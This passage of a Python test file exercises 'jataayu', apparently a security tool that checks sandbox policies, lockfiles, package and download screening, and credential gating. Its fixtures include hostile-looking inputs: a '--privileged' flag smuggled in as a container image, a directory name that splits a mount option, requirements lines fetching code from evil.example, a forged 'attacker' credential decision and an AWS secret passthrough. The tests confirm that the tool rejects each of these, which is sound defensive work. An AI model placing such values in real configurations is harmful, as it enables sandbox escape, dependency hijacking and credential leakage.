            {"version": 1, "sandbox_profiles": {"p": {"runner": "bwrap", "network": "none"}}}
        )
        out2 = tmp_path / "out2"
        out2.mkdir()
        (out2 / "partial.bin").write_bytes(b"written-before-timeout")

        def _fake_timeout(*_a, **_kw):
            raise subprocess.TimeoutExpired(cmd=["bwrap"], timeout=1)

        monkeypatch.setattr("jataayu.execution.subprocess.run", _fake_timeout)
        res = jataayu_run_sandboxed(
            "p",
            ["sleep", "99"],
            policy=pol,
            output_dir=out2,
            check_runner_available=False,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert res["timed_out"] is True
        assert jataayu_is_output_tainted(out2 / "partial.bin") is True
        obs = summarize(ledger.read_text().splitlines())
        assert sum(g["runs"] for g in obs["execution_taint"]) == 1

    def test_p0_2_sandbox_flag_injection_systemd_env_and_allowlist_fail_closed(self, tmp_path):
        # Docker/Podman flag injection via image rejected
        with pytest.raises(ValueError, match="OCI image"):
            PolicyLoader.from_dict(
                {
                    "version": 1,
                    "sandbox_profiles": {"bad": {"runner": "docker", "image": "--privileged"}},
                }
            )

        # Empty forbid_paths rejected
        with pytest.raises(ValueError, match="forbid_paths cannot be empty"):
            PolicyLoader.from_dict(
                {"version": 1, "sandbox_profiles": {"bad": {"runner": "bwrap", "forbid_paths": []}}}
            )

        # Space-splitting output_dir rejected
        pol = PolicyLoader.from_dict(
            {
                "version": 1,
                "sandbox_profiles": {
                    "sd": {"runner": "systemd-run", "network": "none"},
                    "allow": {
                        "runner": "bwrap",
                        "network": "allowlist",
                        "egress_allowlist": ["pypi.org"],
                    },
                },
            }
        )
        bad_dir = tmp_path / "out etc"
        bad_dir.mkdir()
        with pytest.raises(ValueError, match="unsafe mount/option"):
            jataayu_build_sandbox_command(
                pol.get_sandbox_profile("sd"),
                ["id"],
                output_dir=bad_dir,
                check_runner_available=False,
            )

        # systemd-run wraps command in `env -i` to scrub ambient manager secrets
        good_out = tmp_path / "clean_out"
        good_out.mkdir()
        argv_sd = jataayu_build_sandbox_command(
            pol.get_sandbox_profile("sd"),
            ["id"],
            output_dir=good_out,
            check_runner_available=False,
        )
        assert "-i" in argv_sd

        # network=allowlist without explicit egress enforcement fails closed
        with pytest.raises(SandboxUnavailableError, match="egress_allowlist"):
            jataayu_build_sandbox_command(
                pol.get_sandbox_profile("allow"),
                ["id"],
                check_runner_available=False,
            )

    def test_p0_3_lockfile_fail_closed_and_v1_sha512_and_multiwheel(self, tmp_path):
        # Malicious requirements.txt with VCS/URL/unpinned/-e must NOT return quarantined=0
        req_bad = tmp_path / "requirements.txt"
        req_bad.write_text(
            "git+https://evil.example/repo.git\n"
            "pkg>=1.0\n"
            "-e ./local\n"
            "--extra-index-url https://evil.example/simple\n"
        )
        rep_bad = jataayu_screen_lockfile(req_bad, emit_receipt=False)
        assert rep_bad["total"] == 4
        assert rep_bad["quarantined"] == 4

        # package-lock.json v1 with sha512 SRI integrity parses cleanly (no missing_hash)
        sri512 = "sha512-" + base64.b64encode(hashlib.sha512(b"v1-pkg").digest()).decode()
        plock_v1 = tmp_path / "package-lock.json"
        plock_v1.write_text(
            json.dumps(
                {
                    "lockfileVersion": 1,
                    "dependencies": {
                        "left-pad": {"version": "1.3.0", "integrity": sri512},
                    },
                }
            )
        )
        rep_v1 = jataayu_screen_lockfile(plock_v1, emit_receipt=False)
        assert rep_v1["total"] == 1
        assert "missing_hash" not in rep_v1["stamps"][0]["jataayu_categories"]

        # uv.lock checks ALL wheels AND sdist
        h1 = _sha256_bytes(b"wheel-linux")
        h2 = _sha256_bytes(b"wheel-macos")
        uv = tmp_path / "uv.lock"
        uv.write_text(
            f'version = 1\n\n[[package]]\nname = "demo"\nversion = "1.0.0"\n'
            f'wheels = [{{ hash = "{h1}" }}, {{ hash = "{h2}" }}]\n'
            f'sdist = {{ hash = "{h2}" }}\n'
        )
        rep_uv = jataayu_screen_lockfile(uv, emit_receipt=False)
        assert rep_uv["total"] == 3

    def test_p0_4_pep517_zip_sdist_and_corrupt_package_json_fail_closed(self, tmp_path):
        zip_sdist = tmp_path / "pep517-1.0.0.zip"
        with zipfile.ZipFile(zip_sdist, "w") as zf:
            zf.writestr(
                "pep517-1.0.0/pyproject.toml",
                '[build-system]\nrequires = ["setuptools"]\nbuild-backend = "custom_backend"\nbackend-path = ["."]\n',
            )
        st = jataayu_screen_package(
            "pep517", "1.0.0", artifact_path=zip_sdist, cooldown_hours=0.0, emit_receipt=False
        )
        assert st["jataayu_verdict"] == "HIGH"
        assert "sdist_build_hook" in st["jataayu_categories"]

        bad_npm = tmp_path / "badnpm-1.0.0.tgz"
        with tarfile.open(bad_npm, "w:gz") as tf:
            raw = b"{not valid json"
            info = tarfile.TarInfo("package/package.json")
            info.size = len(raw)
            tf.addfile(info, io.BytesIO(raw))
        st_npm = jataayu_screen_package(
            "badnpm",
            "1.0.0",
            ecosystem="npm",
            artifact_path=bad_npm,
            cooldown_hours=0.0,
            emit_receipt=False,
        )
        assert st_npm["jataayu_verdict"] == "HIGH"
        assert "corrupt_package_manifest" in st_npm["jataayu_categories"]

    def test_p1_5_and_6_cooldown_nan_missing_ts_missing_pub_oversized_script_and_archive_dl(
        self, tmp_path
    ):
        # cooldown_hours: nan rejected
        with pytest.raises(ValueError, match="finite number"):
            PolicyLoader.from_dict(
                {"version": 1, "artifact_policy": {"cooldown_hours": float("nan")}}
            )

        # version-bumped missing published_at -> HIGH quarantined; missing publisher -> HIGH
        reg_path = tmp_path / "pins.json"
        reg_path.write_text(
            json.dumps(
                {
                    "version": 1,
                    "artifacts": {
                        "pypi:demo@1.0.0": {
                            "sha256": _sha256_bytes(b"v1"),
                            "publisher": "maint",
                            "status": "pinned",
                        }
                    },
                    "keys": {},
                }
            )
        )
        st_no_ts = jataayu_screen_package(
            "demo",
            "1.1.0",
            sha256=_sha256_bytes(b"v1.1"),
            publisher="maint",
            published_at=None,
            registry_path=reg_path,
            emit_receipt=False,
        )
        assert st_no_ts["jataayu_verdict"] == "HIGH"
        assert st_no_ts["jataayu_quarantined"] is True
        assert "missing_release_timestamp" in st_no_ts["jataayu_categories"]

        st_no_pub = jataayu_screen_package(
            "demo",
            "1.0.0",
            sha256=_sha256_bytes(b"v1"),
            publisher=None,
            registry_path=reg_path,
            emit_receipt=False,
        )
        assert st_no_pub["jataayu_verdict"] == "HIGH"
        assert "missing_publisher" in st_no_pub["jataayu_categories"]

        # >2MB padded script fails closed (oversized_script)
        big_sh = tmp_path / "padded.sh"
        big_sh.write_bytes(b"#!/bin/sh\n" + (b"#" * (2 * 1024 * 1024 + 128)))
        st_big = jataayu_screen_download(big_sh, url="https://ex.com/padded.sh", emit_receipt=False)
        assert st_big["jataayu_verdict"] == "HIGH"
        assert "oversized_script" in st_big["jataayu_categories"]

        # Unverified archive download quarantined
        arc = tmp_path / "release.zip"
        with zipfile.ZipFile(arc, "w") as zf:
            zf.writestr("README.txt", "hi")
        st_arc = jataayu_screen_download(arc, url="https://ex.com/release.zip", emit_receipt=False)
        assert st_arc["jataayu_verdict"] == "HIGH"
        assert "unverified_archive" in st_arc["jataayu_categories"]

        # signature_verified=False preserves key_continuity="changed" even with pinned key
        kreg = tmp_path / "keys.yml"
        jataayu_pin_key(kreg, "ex.com", "k1", pinned_by="ops", emit_receipt=False)
        st_badsig = jataayu_screen_download(
            arc,
            url="https://ex.com/release.zip",
            key_id="k1",
            signature_verified=False,
            registry_path=kreg,
            emit_receipt=False,
        )
        assert st_badsig["artifact_key_continuity"] == "changed"
        assert "signature_invalid" in st_badsig["jataayu_categories"]

    def test_p1_7_forged_decision_and_backend_binding_and_passthrough_scrub(self):
        from jataayu import CredentialDecision

        # Directly instantiated forged CredentialDecision rejected by all backends
        forged = CredentialDecision(
            decision="ALLOW_DIRECT",
            reason="forged",
            requester_id="attacker",
            credential_class="deploy-key",
            task_id="t1",
            taint_state="clean",
            sandbox_active=False,
        )
        env_be = EnvExecBackend({"deploy-key": {"DEPLOY_KEY": "secret"}})
        with pytest.raises(CredentialDeniedError, match="forged"):
            env_be.acquire(forged)

        # Sensitive base_passthrough rejected
        pol = PolicyLoader.from_dict(
            {
                "version": 1,
                "credential_policy": {
                    "classes": {
                        "deploy-key": {
                            "mode": "direct_allowed",
                            "allowed_requesters": ["bot"],
                            "backend": "env-exec",
                        },
                        "other-key": {
                            "mode": "direct_allowed",
                            "allowed_requesters": ["bot"],
                            "backend": "systemd-creds",
                        },
                    }
                },
            }
        )
        d_env = jataayu_authorize_credential(
            requester_id="bot",
            credential_class="deploy-key",
            task_id="t1",
            policy=pol,
            emit_receipt=False,
        )
        with pytest.raises(ValueError, match="credential-like env var"):
            env_be.build_child_env(d_env, base_passthrough=["PATH", "AWS_SECRET_ACCESS_KEY"])

        # Backend mismatch rejected
        d_other = jataayu_authorize_credential(
            requester_id="bot",
            credential_class="other-key",
            task_id="t2",
            policy=pol,
            emit_receipt=False,
        )
        with pytest.raises(CredentialDeniedError, match="bound to backend"):
            env_be.acquire(d_other)

        # Tainted denial receipt carries same policy_version cohort as clean decision
        d_taint = jataayu_authorize_credential(
            requester_id="bot",
            credential_class="deploy-key",
            task_id="t3",
            taint_state="tainted",
            policy=pol,
            emit_receipt=False,
        )
        assert d_taint.decision == "DENY"
        assert d_taint.policy_version == d_env.policy_version

    def test_sha512_npm_pin_loadability_and_nan_kwarg_and_renamed_tar(self, tmp_path):
        from jataayu import make_artifact_receipt

        # 1. npm sha512: digest can be pinned in registry, passes loadability, and emits receipt hash prefix
        sha512_hex = f"sha512:{hashlib.sha512(b'lodash-4.17.21').hexdigest()}"
        reg_path = tmp_path / "npm-pins.json"
        reg_path.write_text(
            json.dumps(
                {
                    "version": 1,
                    "artifacts": {"npm:lodash@4.17.21": {"sha256": sha512_hex, "status": "pinned"}},
                    "keys": {},
                }
            )
        )
        st = jataayu_screen_package(
            "lodash",
            "4.17.21",
            ecosystem="npm",
            sha256=sha512_hex,
            registry_path=reg_path,
            emit_receipt=False,
        )
        assert st["jataayu_verdict"] == "SAFE"
        assert st["artifact_continuity"] == "pinned-match"
        assert (
            jataayu_is_artifact_loadable(st, surface="artifact-package", registry_path=reg_path)
            is True
        )
        rec = make_artifact_receipt(st)
        assert rec["artifact_hash_prefix"] == sha512_hex[:23]

        # 2. Direct cooldown_hours=nan raises ValueError (fail-closed)
        with pytest.raises(ValueError, match="finite non-negative"):
            jataayu_screen_package(
                "demo",
                "1.0.0",
                sha256=_sha256_bytes(b"x"),
                cooldown_hours=float("nan"),
                emit_receipt=False,
            )

        # 3. Uncompressed raw .tar renamed to .dat is detected via ustar header and quarantined
        raw_tar = tmp_path / "payload.dat"
        with tarfile.open(raw_tar, "w") as tf:
            data = b"hello"
            info = tarfile.TarInfo("readme.txt")
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
        st_tar = jataayu_screen_download(
            raw_tar, url="https://ex.com/payload.dat", emit_receipt=False
        )
        assert st_tar["jataayu_verdict"] == "HIGH"
        assert "unverified_archive" in st_tar["jataayu_categories"]
